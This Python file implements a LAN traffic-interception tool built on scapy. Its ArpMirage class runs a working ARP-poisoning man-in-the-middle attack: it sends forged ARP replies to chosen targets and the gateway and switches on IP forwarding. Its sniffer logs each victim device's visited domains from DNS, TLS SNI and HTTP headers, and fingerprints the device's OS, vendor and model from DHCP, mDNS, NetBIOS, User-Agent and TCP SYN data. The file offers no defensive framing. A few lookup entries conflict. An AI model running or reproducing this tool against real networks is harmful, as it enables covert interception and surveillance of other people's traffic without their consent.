import collections
import os
import re
import socket
import threading
import time

HTTP_HOST_RE = re.compile(rb"(?:^|\r?\n)host:\s*([^\r\n:]+)", re.I)
HTTP_UA_RE = re.compile(rb"(?:^|\r?\n)user-agent:\s*([^\r\n]+)", re.I)
TCP_PORT_EXT = 0x0000

try:
    from scapy.all import ARP, DNS, Ether, IP, Raw, TCP, UDP, conf, sendp, sniff, srp1
    _SCAPY = True
except Exception:
    _SCAPY = False


def parse_dns_qname(payload):
    names = []
    if not payload:
        return names
    try:
        from scapy.all import DNS, DNSQR
        pkt = DNS(payload)
        qd = pkt.qd
        if isinstance(qd, DNSQR):
            q = qd.qname
            if isinstance(q, bytes):
                q = q.decode("utf-8", "replace")
            q = q.rstrip(".")
            if q and "." in q:
                names.append(q)
        while isinstance(qd, list):
            for qq in qd:
                q = qq.qname
                if isinstance(q, bytes):
                    q = q.decode("utf-8", "replace")
                q = q.rstrip(".")
                if q and "." in q:
                    names.append(q)
            break
    except Exception:
        pass
    return names


def parse_tls_sni(payload):
    data = payload
    if not data or len(data) < 5 or data[0] != 0x16:
        return None
    try:
        if len(data) < 5 + 4:
            return None
        rec_len = int.from_bytes(data[3:5], "big")
        hs_type = data[5]
        if hs_type != 0x01:
            return None
        body = data[9:]
        if len(body) < 35:
            return None
        sess_len = body[34]
        pos = 35 + sess_len
        if pos + 2 > len(body):
            return None
        cs_len = int.from_bytes(body[pos:pos + 2], "big")
        pos += 2 + cs_len
        if pos + 1 > len(body):
            return None
        comp_len = body[pos]
        pos += 1 + comp_len
        if pos + 2 > len(body):
            return None
        ext_total = int.from_bytes(body[pos:pos + 2], "big")
        pos += 2
        end = min(pos + ext_total, len(body))
        while pos + 4 <= end:
            etype = int.from_bytes(body[pos:pos + 2], "big")
            elen = int.from_bytes(body[pos + 2:pos + 4], "big")
            pos += 4
            if pos + elen > end:
                break
            if etype == TCP_PORT_EXT:
                ep = pos
                if ep + 2 > end:
                    break
                names_total = int.from_bytes(body[ep:ep + 2], "big")
                ep += 2
                names_end = min(ep + names_total, end)
                while ep + 3 <= names_end:
                    ntype = body[ep]
                    nlen = int.from_bytes(body[ep + 1:ep + 3], "big")
                    ep += 3
                    if ep + nlen > names_end:
                        break
                    if ntype == 0:
                        name = body[ep:ep + nlen].decode("utf-8", "replace")
                        if name:
                            return name
                    ep += nlen
            pos += elen
    except Exception:
        return None
    return None


def parse_http_host(payload):
    m = HTTP_HOST_RE.search(payload)
    if not m:
        return None
    host = m.group(1).decode("latin-1", "replace").strip().lower()
    host = host.split(":", 1)[0]
    return host or None


def parse_http_ua(payload):
    m = HTTP_UA_RE.search(payload)
    if not m:
        return None
    return m.group(1).decode("latin-1", "replace").strip() or None


UA_OS_RULES = [
    (re.compile(r"windows nt (\d+\.\d+)"), "Windows", "PC"),
    (re.compile(r"iphone os (\d+)_(\d+)"), "iOS", "phone"),
    (re.compile(r"ipad[^)]* os (\d+)_(\d+)"), "iPadOS", "tablet"),
    (re.compile(r"android (\d+(?:\.\d+)*)"), "Android", "phone"),
    (re.compile(r"macintosh"), "macOS", "PC"),
    (re.compile(r"playstation (\d+)"), "PlayStation", "console"),
    (re.compile(r"xbox"), "Xbox", "console"),
    (re.compile(r"kindle"), "Kindle", "tablet"),
    (re.compile(r"smarttv|bravia|tizen|webos|vizio|roku"), "Smart TV", "TV"),
    (re.compile(r"curl"), "curl", "tool"),
    (re.compile(r"wget"), "wget", "tool"),
    (re.compile(r"go-http-client"), "Go-http", "tool"),
    (re.compile(r"^python-requests|^python "), "Python", "tool"),
]


def parse_ua(ua):
    """Best-effort OS / device-type + model hints from a User-Agent."""
    u = ua.lower()
    h = {}
    for rx, os_, dt in UA_OS_RULES:
        m = rx.search(u)
        if m:
            h["os"] = os_ + (f" {'.'.join(m.groups())}" if m.groups() else "")
            h["devtype"] = dt
            break
    m = re.search(r"android [\d.]+;\s*([^;()]+)", ua, re.I)
    if m:
        h["model"] = re.sub(r"\s+build/.*", "", m.group(1), flags=re.I).strip()
    return h or None


def parse_dhcp(payload):
    """BOOTP/DHCP request: option 12 hostname, option 60 vendor class."""
    if not payload or len(payload) < 240 or payload[0] != 1:
        return None
    magic = payload.find(b"\x63\x82\x53\x63")
    if magic < 0:
        return None
    h = {}
    pos = magic + 4
    while pos + 2 <= len(payload):
        code = payload[pos]
        if code == 255:
            break
        plen = payload[pos + 1]
        pos += 2
        if pos + plen > len(payload):
            break
        data = payload[pos:pos + plen]
        if code == 12 and data:
            try:
                h["hostname"] = data.decode("utf-8", "replace").strip() or None
            except Exception:
                pass
        elif code == 60 and data:
            v = data.decode("latin-1", "replace").lower()
            if v.startswith("msft"):
                h["os"] = "Windows"
            elif v.startswith("dhcpcd"):
                h["os"] = "Android/Linux"
            elif v.startswith("dhcp-identifier"):
                h["os"] = "Apple"
        pos += plen
    return h if any(v for v in h.values()) else None


def parse_nbns(payload):
    """NetBIOS name-service response: workstation name (Windows)."""
    if not payload or len(payload) < 56:
        return None
    qn = int.from_bytes(payload[4:6], "big")
    an = int.from_bytes(payload[6:8], "big")
    if an == 0:
        return None
    pos = 12 + 36 * qn
    if pos + 32 > len(payload):
        return None
    name = payload[pos:pos + 16].split(b"\x00", 1)[0].rstrip(b" ")
    suffix = payload[pos + 16] if pos + 16 < len(payload) else 0
    if suffix not in (0x00, 0x03, 0x20) or not name:
        return None
    try:
        return {"hostname": name.decode("latin-1", "replace").strip() or None}
    except Exception:
        return None


def _dns_name(buf, pos, depth=0):
    """Decompress a DNS/mDNS name; returns (name, new_pos)."""
    if depth > 32:
        return None, pos
    labels = []
    while pos < len(buf):
        l = buf[pos]
        if l == 0:
            return ".".join(labels), pos + 1
        if l & 0xC0 == 0xC0:
            if pos + 1 >= len(buf):
                return None, pos
            ptr = ((l & 0x3F) << 8) | buf[pos + 1]
            sub, _ = _dns_name(buf, ptr, depth + 1)
            if sub:
                labels.append(sub)
            return ".".join(labels), pos + 2
        if l & 0xC0:
            return None, pos
        if pos + 1 + l > len(buf):
            return None, pos
        labels.append(buf[pos + 1:pos + 1 + l].decode("latin-1", "replace"))
        pos += 1 + l
    return None, pos


def parse_mdns(payload):
    """mDNS: PTR/SRV hostnames + _device-info TXT (model/manufacturer/osvers)."""
    if not payload or len(payload) < 12:
        return None
    qd = int.from_bytes(payload[4:6], "big")
    an = int.from_bytes(payload[6:8], "big")
    h = {}
    pos = 12
    for _ in range(qd):
        _n, pos = _dns_name(payload, pos)
        pos += 4
        if pos > len(payload):
            return h if h else None
    for _ in range(an):
        if pos >= len(payload):
            break
        name, pos = _dns_name(payload, pos)
        if pos + 10 > len(payload):
            break
        typ = int.from_bytes(payload[pos:pos + 2], "big")
        rdlen = int.from_bytes(payload[pos + 8:pos + 10], "big")
        pos += 10
        if pos + rdlen > len(payload):
            break
        rd_start = pos
        rdata = payload[rd_start:rd_start + rdlen]
        pos = rd_start + rdlen
        if typ == 16:
            off = 0
            txt = {}
            while off < len(rdata):
                l = rdata[off]
                off += 1
                if off + l > len(rdata):
                    break
                s = rdata[off:off + l].decode("utf-8", "replace")
                off += l
                if "=" in s:
                    k, v = s.split("=", 1)
                    txt[k.lower()] = v
            for k in ("model", "manufacturer", "osvers"):
                if txt.get(k):
                    h[k] = txt[k]
        elif typ in (12, 33):
            target, _ = _dns_name(payload, rd_start + (6 if typ == 33 else 0))
            if target and not target.startswith("_"):
                h.setdefault("hostname", target.split(".")[0])
        elif typ in (1, 28):
            if name and not name.startswith("_") and not h.get("hostname"):
                h["hostname"] = name.split(".")[0]
    return h if h else None


def tcp_fp(ttl, window, mss=None, wscale=None, sack=False, ts=False):
    """Passive TCP SYN heuristic -> OS family. Best effort."""
    if not window:
        return None
    if ttl <= 64:
        if window == 65535:
            if mss in (1460, 1440, 8961) and wscale in (3, 6, 7):
                return "Apple (macOS/iOS)"
            return "Unix-like (TTL64)"
        if window in (64240, 64000) and wscale in (7, 8):
            return "Linux (Chrome/Android)"
        if window in (29200, 2920, 14600):
            return "Linux"
        return "Unix-like (TTL64)"
    if ttl <= 128:
        if window in (64240, 65535, 8192, 16384):
            return "Windows"
        return "Windows?"
    return "?"


OUI_VENDORS = {
    "00:03:93": "Apple", "00:0a:95": "Apple", "00:1b:63": "Apple",
    "00:1f:03": "Apple", "00:23:df": "Apple", "00:25:00": "Apple",
    "00:26:bb": "Apple", "3c:07:54": "Apple", "40:3c:fc": "Apple",
    "88:66:5a": "Apple", "ac:bc:32": "Apple", "dc:2b:2a": "Apple",
    "e8:50:8b": "Apple", "f4:0f:24": "Apple", "f8:1e:df": "Apple",
    "a4:5e:60": "Apple", "00:17:f2": "Apple",
    "00:15:99": "Samsung", "58:6b:14": "Samsung", "8c:85:90": "Samsung",
    "5c:50:15": "Samsung", "00:02:78": "Samsung",
    "00:1a:11": "Google", "5c:8a:fd": "Google", "ac:cf:85": "Google",
    "94:eb:2c": "Google", "18:b4:30": "Google", "f4:f5:d8": "Google",
    "b4:5c:9c": "Google",
    "10:bf:48": "Xiaomi", "28:6c:07": "Xiaomi", "64:cc:2e": "Xiaomi",
    "00:9e:c8": "Huawei", "f8:aa:bd": "Huawei", "a8:57:4e": "Huawei",
    "00:9d:8b": "Oppo", "30:14:4a": "Oppo",
    "00:6b:82": "Vivo", "30:07:2d": "Vivo",
    "00:23:76": "HTC", "f8:8f:ca": "HTC",
    "00:1e:32": "LG", "b8:e8:56": "LG",
    "58:cb:52": "Motorola", "5c:8d:4e": "Motorola",
    "a4:77:33": "Sony", "ac:9b:0a": "Sony", "08:96:d7": "Sony (PlayStation)",
    "00:1f:32": "Nintendo", "68:ab:1e": "Nintendo",
    "00:1d:ec": "Microsoft", "48:8d:36": "Microsoft", "dc:0c:5c": "Microsoft",
    "dc:2c:26": "Microsoft", "04:2f:56": "Microsoft",
    "00:04:4b": "NVIDIA", "48:b0:2d": "NVIDIA",
    "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi",
    "24:0a:c4": "Espressif", "24:6f:28": "Espressif", "30:ae:a4": "Espressif",
    "24:0a:c4": "Espressif",
    "f0:27:2d": "Amazon", "48:ad:08": "Amazon", "34:d2:70": "Amazon",
    "8c:15:c7": "Amazon (Echo)", "68:37:e9": "Amazon (Echo)",
    "00:05:cd": "ASUS", "10:bf:48": "ASUS", "54:27:58": "ASUS",
    "00:0c:6e": "TP-Link", "50:c7:bf": "TP-Link", "80:2f:dd": "TP-Link",
    "00:1b:11": "Netgear", "a0:40:a0": "Netgear", "9c:3d:cf": "Netgear",
    "00:1d:7e": "D-Link", "28:10:7b": "D-Link", "1c:60:de": "D-Link",
    "00:1a:1a": "Linksys", "a8:8e:24": "Linksys",
    "00:0c:83": "Ubiquiti", "24:a4:3c": "Ubiquiti",
    "2c:c8:1b": "MikroTik", "00:18:34": "MikroTik",
    "00:13:ce": "Texas Instruments", "00:12:eb": "Broadcom",
    "e8:4e:06": "Qualcomm", "c0:ee:fb": "MediaTek",
    "00:1a:ef": "Intel", "3c:97:0e": "Intel",
    "00:14:22": "Dell", "f8:bc:12": "Dell", "00:1e:c9": "Dell",
    "00:25:b3": "HP", "3c:d9:2b": "HP",
    "00:1c:c4": "Lenovo", "54:ee:75": "Lenovo",
    "00:0f:8f": "Acer", "34:17:eb": "Acer",
    "00:23:4e": "Intel (PC)", "00:1f:16": "Google (Nest)", "18:b4:30": "Google (Nest)",
}


def oui_vendor(mac):
    if not mac or mac == "?":
        return ""
    key = mac.replace(":", "").lower()
    key = ":".join([key[i:i + 2] for i in range(0, 6, 2)])
    return OUI_VENDORS.get(key, "")


DEV_TYPE_RULES = [
    (re.compile(r"\b(sm-|galaxy)"), "Samsung Galaxy"),
    (re.compile(r"\bpixel\b"), "Google Pixel"),
    (re.compile(r"\biphone\b"), "iPhone"),
    (re.compile(r"\bipad\b"), "iPad"),
    (re.compile(r"macbook|imac|mac mini|mac pro"), "Mac"),
    (re.compile(r"playstation|ps4|ps5"), "PlayStation"),
    (re.compile(r"\bxbox\b"), "Xbox"),
    (re.compile(r"\bswitch\b"), "Nintendo Switch"),
    (re.compile(r"\bkindle\b"), "Kindle"),
    (re.compile(r"\becho\b"), "Amazon Echo"),
    (re.compile(r"fire tv|roku"), "TV box"),
    (re.compile(r"chromecast|nest"), "Google Home"),
    (re.compile(r"smarttv|bravia|webos|tizen|vizio"), "Smart TV"),
    (re.compile(r"esp32|esp8266"), "ESP32 (IoT)"),
    (re.compile(r"raspberr"), "Raspberry Pi"),
    (re.compile(r"desktop-"), "Windows PC"),
]


def classify_device(vendor="", model="", hostname="", os_="", manufacturer=""):
    hay = f"{manufacturer} {model} {hostname} {vendor}".lower()
    for rx, dt in DEV_TYPE_RULES:
        if rx.search(hay):
            return dt
    if os_.startswith("Windows"):
        return "PC"
    if os_.startswith("Android"):
        return "Android phone"
    if os_.startswith("iOS"):
        return "iPhone/iPad"
    if os_ == "Linux":
        return "Linux device"
    if vendor in ("Apple", "Samsung", "Google", "Microsoft", "Amazon", "Sony"):
        return f"{vendor} device"
    return "?"


def compose_os(dev):
    """Displayable OS string from stored identity hints."""
    if dev.get("os"):
        return dev["os"]
    vers = dev.get("osvers") or ""
    model = (dev.get("model") or "").lower()
    if model.startswith("iphone"):
        return "iOS" + (f" {vers}" if vers else "")
    if model.startswith("ipad"):
        return "iPadOS" + (f" {vers}" if vers else "")
    if dev.get("manufacturer") or model:
        return "Android" + (f" {vers}" if vers else "")
    return ""


def extract_identity(pkt):
    """Passive identity hints from one packet (never raises)."""
    try:
        hints = {}
        if pkt.haslayer(UDP):
            udp = pkt[UDP]
            if udp.dport == 5353 or udp.sport == 5353:
                h = parse_mdns(bytes(udp.payload))
            elif udp.dport == 137 or udp.sport == 137:
                h = parse_nbns(bytes(udp.payload))
            elif udp.dport in (67, 68) or udp.sport in (67, 68):
                h = parse_dhcp(bytes(udp.payload))
            else:
                h = None
            if h:
                hints.update(h)
        if pkt.haslayer(TCP):
            tcp = pkt[TCP]
            if tcp.dport == 80 and pkt.haslayer(Raw):
                ua = parse_http_ua(bytes(pkt[Raw].load))
                if ua:
                    h = parse_ua(ua)
                    if h:
                        hints.update(h)
            if tcp.flags & 0x02 and not (tcp.flags & 0x10):
                ip = pkt.getlayer(IP)
                opts = dict(getattr(tcp, "options", []) or [])
                fp = tcp_fp(ip.ttl if ip else 64, tcp.window,
                            opts.get("MSS"), opts.get("WScale"),
                            "SAckOK" in opts, "Timestamp" in opts)
                if fp:
                    hints.setdefault("os", fp)
        return hints or None
    except Exception:
        return None


def classify(pkt):
    out = classify_via(pkt)
    return out[:2] if out else None


def classify_via(pkt):
    if not _SCAPY:
        return None
    ip = pkt.getlayer(IP)
    if ip is None:
        return None
    src = ip.src
    if pkt.haslayer(DNS):
        names = parse_dns_qname(bytes(pkt[DNS]))
        if names:
            return src, names[0], "DNS"
    if pkt.haslayer(TCP) and pkt.haslayer(Raw):
        tcp = pkt[TCP]
        load = bytes(pkt[Raw].load)
        if tcp.dport == 443:
            d = parse_tls_sni(load)
            if d:
                return src, d, "SNI"
        elif tcp.dport == 80:
            d = parse_http_host(load)
            if d:
                return src, d, "HTTP"
    return None


def _is_mdns_noise(domain):
    """mDNS/LLMNR service announcements are identity, not sites."""
    l = domain.lower().rstrip(".")
    if l.startswith("_"):
        return True
    if l.endswith((".local", ".in-addr.arpa", ".arpa")):
        return True
    return "_dns-sd" in l or "_tcp" in l or "_udp" in l


class TrafficStore:
    IDENTITY = ("mac", "vendor", "hostname", "os", "manufacturer", "model",
                "osvers", "devtype")

    def __init__(self):
        self._lock = threading.Lock()
        self.devices = {}
        self.events = collections.deque(maxlen=300)

    def _dev(self, ip):
        d = self.devices.setdefault(ip, {"mac": "?", "vendor": "?", "hostname": "",
                                          "os": "", "manufacturer": "", "model": "",
                                          "osvers": "", "devtype": "", "sites": {}})
        return d

    def note(self, ip, domain, via="DNS"):
        if not domain or _is_mdns_noise(domain):
            return
        now = int(time.time())
        with self._lock:
            d = self._dev(ip)
            s = d["sites"].setdefault(domain, {"n": 0, "last": 0})
            s["n"] += 1
            s["last"] = now
            d["last_seen"] = now
            self.events.append((now, ip, domain, via))

    def identify(self, ip, hints):
        if not hints:
            return
        with self._lock:
            d = self._dev(ip)
            for k, v in hints.items():
                if k in self.IDENTITY and v and (k not in d or not d[k] or d[k] == "?"):
                    d[k] = v

    def set_device(self, ip, mac="?", vendor="?"):
        with self._lock:
            d = self._dev(ip)
            if mac != "?":
                d["mac"] = mac
            if vendor != "?":
                d["vendor"] = vendor

    def clear_sites(self):
        with self._lock:
            for v in self.devices.values():
                v["sites"] = {}

    def drain_feed(self):
        with self._lock:
            out = list(self.events)
            self.events.clear()
            return out

    def total_hits(self):
        with self._lock:
            return sum(s["n"] for v in self.devices.values() for s in v["sites"].values())

    def snapshot(self):
        with self._lock:
            out = {}
            for ip, v in self.devices.items():
                d = {k: v.get(k, "") for k in self.IDENTITY}
                d["mac"] = v.get("mac", "?")
                d["vendor"] = v.get("vendor", "?")
                d["last_seen"] = v.get("last_seen", 0)
                d["sites"] = {k: dict(s) for k, s in v["sites"].items()}
                out[ip] = d
            return out


def _mac_for(ip, iface):
    ans = srp1(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), iface=iface, timeout=2, verbose=0)
    return ans.hwsrc if ans else None


class ArpMirage:
    def __init__(self, iface, targets, gateway, restore=True):
        self.iface = iface
        self.targets = list(targets)
        self.gateway = gateway
        self.restore = restore
        self._stop = threading.Event()
        self._thread = None
        self._fwd_old = None
        self.tmacs = {}

    def _sysctl(self, v):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write(v)
        except OSError:
            pass

    def start(self):
        if not _SCAPY:
            raise RuntimeError("scapy unavailable")
        gmac = _mac_for(self.gateway, self.iface)
        if not gmac:
            raise RuntimeError("gateway MAC unknown — cannot poison")
        for t in self.targets:
            tm = _mac_for(t, self.iface)
            if tm:
                self.tmacs[t] = tm
        if not self.tmacs:
            raise RuntimeError("no target MACs resolved")
        try:
            with open("/proc/sys/net/ipv4/ip_forward") as f:
                self._fwd_old = f.read().strip()
        except OSError:
            self._fwd_old = None
        self._sysctl("1")
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()
        return len(self.tmacs)

    def _run(self):
        while not self._stop.is_set():
            for t, tm in self.tmacs.items():
                sendp(Ether(dst=tm) / ARP(op=2, psrc=self.gateway, pdst=t, hwdst=tm),
                      iface=self.iface, verbose=0)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=t, pdst=self.gateway),
                      iface=self.iface, verbose=0)
            self._stop.wait(1.5)

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=5)
        if self.restore:
            for t, tm in self.tmacs.items():
                sendp(Ether(dst=tm) / ARP(op=2, psrc=self.gateway, pdst=t, hwdst=tm),
                      iface=self.iface, verbose=0)
                sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=self.gateway, pdst=t),
                      iface=self.iface, verbose=0)
                gmac = _mac_for(self.gateway, self.iface)
                if gmac:
                    sendp(Ether(dst=gmac) / ARP(op=2, psrc=t, pdst=self.gateway, hwdst=gmac),
                          iface=self.iface, verbose=0)
        if self._fwd_old is not None:
            self._sysctl(self._fwd_old)


class Sniffer:
    def __init__(self, iface, store, our_ip=None, lan=None, bpf=None):
        self.iface = iface
        self.store = store
        self.our_ip = our_ip
        self.lan = lan
        self.bpf = bpf or ("(udp port 53) or (udp port 5353) or (udp port 67) or "
                           "(udp port 68) or (udp port 137) or (tcp port 443) or "
                           "(tcp port 80) or (tcp[tcpflags] & tcp-syn != 0)")
        self._stop = threading.Event()
        self._thread = None

    def _prn(self, pkt):
        out = classify_via(pkt)
        if out:
            src, domain, via = out
            if src == self.our_ip:
                return
            self.store.note(src, domain, via)
        try:
            ip = pkt.getlayer(IP)
            if ip is None:
                return
            src = ip.src
            if not src or src == self.our_ip:
                return
            if self.lan and not src.startswith(self.lan):
                return
            hints = extract_identity(pkt)
            if hints:
                if pkt.haslayer(Ether):
                    hints.setdefault("mac", pkt[Ether].src)
                    hints.setdefault("vendor", oui_vendor(pkt[Ether].src))
                self.store.identify(src, hints)
        except Exception:
            pass

    def start(self):
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def _run(self):
        sniff(iface=self.iface, prn=self._prn, store=False, filter=self.bpf,
              stop_filter=lambda p: self._stop.is_set())

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=5)
